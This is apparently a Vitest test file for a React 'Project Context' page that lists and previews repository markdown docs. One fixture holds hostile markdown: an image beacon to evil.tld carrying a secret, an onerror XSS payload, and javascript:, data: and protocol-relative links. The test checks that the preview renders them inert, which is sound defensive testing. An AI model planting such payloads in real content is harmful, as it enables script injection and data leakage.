import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import type { ProjectDoc, ProjectDocList } from "@devdigest/shared";
import { jsonResponse, renderWithProviders } from "@/test/utils";
import { ProjectContextView } from "./ProjectContextView";

const REPO = "11111111-1111-4111-8111-111111111111";
const replace = vi.fn();
let params = new URLSearchParams();
let repoState = { repos: [{ id: REPO }], reposLoaded: true };

vi.mock("next/navigation", () => ({
  useRouter: () => ({ replace }),
  useSearchParams: () => params,
}));
vi.mock("@/lib/repo-context", () => ({ useActiveRepo: () => repoState }));

const doc = (over: Partial<ProjectDoc> & { path: string }): ProjectDoc => ({
  type: "docs",
  tokens: 100,
  status: "ok",
  used_by: 0,
  ...over,
});

const baseList: ProjectDocList = {
  repo_id: REPO,
  pattern: "**/{specs,docs,insights}/**/*.md",
  cloned: true,
  total_files: 4,
  total_tokens: 1234,
  truncated: false,
  docs: [
    doc({ path: "docs/API.md", tokens: 59, used_by: 3 }),
    doc({ path: "specs/auth/login.md", type: "specs", tokens: 410 }),
    doc({ path: "docs/huge.md", tokens: null, status: "too_large" }),
    doc({ path: "insights/bin.md", type: "insights", tokens: null, status: "unreadable" }),
  ],
};

const HOSTILE = [
  "# Title",
  "![pixel](https://evil.tld/leak?q=SECRET)",
  '<img src="https://evil.tld/raw.png" onerror="alert(1)">',
  "[js](javascript:alert(1))",
  "[data](data:text/html,<b>x</b>)",
  "[proto](//evil.tld/x)",
  "[ok](https://example.com/page)",
].join("\n\n");

type ApiOptions = { list?: ProjectDocList | Response; content?: string | Response };

/** Fake API: returns the URLs fetched so a test can count list reads. */
function mockApi({ list = baseList, content = "# Hello\n\nbody" }: ApiOptions = {}) {
  const urls: string[] = [];
  vi.stubGlobal(
    "fetch",
    vi.fn(async (url: string | URL) => {
      const u = new URL(String(url));
      urls.push(u.pathname + u.search);
      if (u.pathname === `/repos/${REPO}/context-docs`) {
        return list instanceof Response ? list.clone() : jsonResponse(list);
      }
      if (u.pathname === `/repos/${REPO}/context-docs/content`) {
        if (content instanceof Response) return content.clone();
        return jsonResponse({ path: u.searchParams.get("path"), type: "docs", tokens: 5, content });
      }
      return jsonResponse({ error: { message: "nope" } }, 404);
    }),
  );
  return urls;
}

beforeEach(() => {
  params = new URLSearchParams();
  repoState = { repos: [{ id: REPO }], reposLoaded: true };
  replace.mockReset();
});
afterEach(() => vi.unstubAllGlobals());

describe("Project Context page", () => {
  it("lists docs with full path, type badge and tokens above the files · tokens footer; selecting writes ?doc=", async () => {
    mockApi();
    renderWithProviders(<ProjectContextView repoId={REPO} />);

    const list = await screen.findByRole("list", { name: "Documents" });
    const row = within(list).getByRole("button", { name: /docs\/API\.md/ });
    expect(row).toHaveTextContent("docs");
    expect(row).toHaveTextContent("≈59 tokens");
    expect(screen.getByText("4 files · ≈1,234 tokens total")).toBeInTheDocument();
    expect(screen.getByText(baseList.pattern)).toBeInTheDocument();

    await userEvent.click(row);
    expect(replace).toHaveBeenCalledWith("?doc=docs%2FAPI.md", { scroll: false });
  });

  it("previews the selected doc read-only: hostile markdown is inert; Used by N agents", async () => {
    params = new URLSearchParams({ doc: "docs/API.md" });
    mockApi({ content: HOSTILE });
    const { container } = renderWithProviders(<ProjectContextView repoId={REPO} />);

    expect(await screen.findByRole("heading", { name: "Title" })).toBeInTheDocument();
    expect(await screen.findByText("Used by 3 agents")).toBeInTheDocument();

    // no networked image, raw HTML stays text (or is dropped), never an element
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("[onerror]")).toBeNull();
    expect(screen.getByTestId("doc-image-placeholder")).toHaveTextContent(
      "[image: pixel] (https://evil.tld/leak?q=SECRET)",
    );

    // dangerous link targets are dropped, a normal https link survives
    for (const name of ["js", "data", "proto"]) {
      expect(screen.getByText(name).closest("a")?.getAttribute("href") ?? null).toBeNull();
    }
    const ok = screen.getByRole("link", { name: "ok" });
    expect(ok).toHaveAttribute("href", "https://example.com/page");
    expect(ok).toHaveAttribute("rel", "noopener noreferrer nofollow");

    // read-only: nothing to edit, create, upload, rename or delete
    expect(screen.queryByRole("button", { name: /edit|create|upload|rename|delete/i })).toBeNull();
    expect(screen.queryByRole("textbox", { name: /content|edit/i })).toBeNull();
  });

  it("marks too large and unreadable docs without a token estimate, and they cannot be opened", async () => {
    mockApi();
    const first = renderWithProviders(<ProjectContextView repoId={REPO} />);

    const big = await screen.findByRole("button", { name: /docs\/huge\.md/ });
    expect(big).toBeDisabled();
    expect(big).toHaveTextContent("too large");
    expect(big).not.toHaveTextContent("tokens");
    const bad = screen.getByRole("button", { name: /insights\/bin\.md/ });
    expect(bad).toBeDisabled();
    expect(bad).toHaveTextContent("unreadable");

    first.unmount();

    // a deep link to such a doc shows why there is no preview and never fetches its text
    params = new URLSearchParams({ doc: "docs/huge.md" });
    const urls = mockApi();
    renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText(/larger than 2 MB/)).toBeInTheDocument();
    expect(urls.some((u) => u.includes("/content"))).toBe(false);
  });

  it("shows placeholders while loading, a list error with retry, and a preview 404 as 'no longer exists'", async () => {
    // loading
    vi.stubGlobal(
      "fetch",
      vi.fn(() => new Promise(() => {})),
    );
    const first = renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(document.querySelectorAll("[aria-busy='true']").length).toBeGreaterThan(0);
    first.unmount();
    vi.unstubAllGlobals();

    // list error, then retry succeeds
    let fail = true;
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => (fail ? jsonResponse({ error: { message: "boom" } }, 500) : jsonResponse(baseList))),
    );
    const second = renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText("Couldn’t load the documents")).toBeInTheDocument();
    fail = false;
    await userEvent.click(screen.getByRole("button", { name: /retry/i }));
    expect(await screen.findByRole("list", { name: "Documents" })).toBeInTheDocument();
    second.unmount();
    vi.unstubAllGlobals();

    // vanished document
    params = new URLSearchParams({ doc: "docs/API.md" });
    mockApi({ content: jsonResponse({ error: { code: "not_found", message: "gone" } }, 404) });
    renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText("This document no longer exists in the repository.")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /retry/i })).toBeInTheDocument();
  });

  it("says so when there are no repositories or the repository is not cloned yet", async () => {
    repoState = { repos: [], reposLoaded: true };
    mockApi();
    const first = renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText("No repositories yet")).toBeInTheDocument();
    first.unmount();

    repoState = { repos: [{ id: REPO }], reposLoaded: true };
    mockApi({ list: { ...baseList, cloned: false, docs: [], total_files: 0, total_tokens: 0 } });
    renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText("Repository not cloned yet")).toBeInTheDocument();
  });

  it("names the pattern when nothing matches it", async () => {
    mockApi({ list: { ...baseList, docs: [], total_files: 0, total_tokens: 0, pattern: "notes/**/*.md" } });
    renderWithProviders(<ProjectContextView repoId={REPO} />);
    expect(await screen.findByText("No documents found")).toBeInTheDocument();
    expect(screen.getByText(/notes\/\*\*\/\*\.md/, { selector: "p, div" })).toBeInTheDocument();
  });

  it("filters by path ignoring case and says when no document matches", async () => {
    mockApi();
    renderWithProviders(<ProjectContextView repoId={REPO} />);
    const filter = await screen.findByRole("searchbox", { name: "Filter documents by path" });

    await userEvent.type(filter, "AUTH");
    const list = screen.getByRole("list", { name: "Documents" });
    expect(within(list).getAllByRole("button")).toHaveLength(1);
    expect(within(list).getByRole("button", { name: /specs\/auth\/login\.md/ })).toBeInTheDocument();

    await userEvent.clear(filter);
    await userEvent.type(filter, "zzz");
    expect(screen.getByText("No documents match “zzz”.")).toBeInTheDocument();
  });

  it("shows the truncation notice with the total and Refresh re-reads the list", async () => {
    const urls = mockApi({ list: { ...baseList, truncated: true, total_files: 1500 } });
    renderWithProviders(<ProjectContextView repoId={REPO} />);

    expect(await screen.findByText("Showing the first 4 of 1,500 documents.")).toBeInTheDocument();
    const reads = () => urls.filter((u) => u === `/repos/${REPO}/context-docs`).length;
    expect(reads()).toBe(1);

    await userEvent.click(screen.getByRole("button", { name: "Refresh" }));
    await waitFor(() => expect(reads()).toBe(2));
  });
});
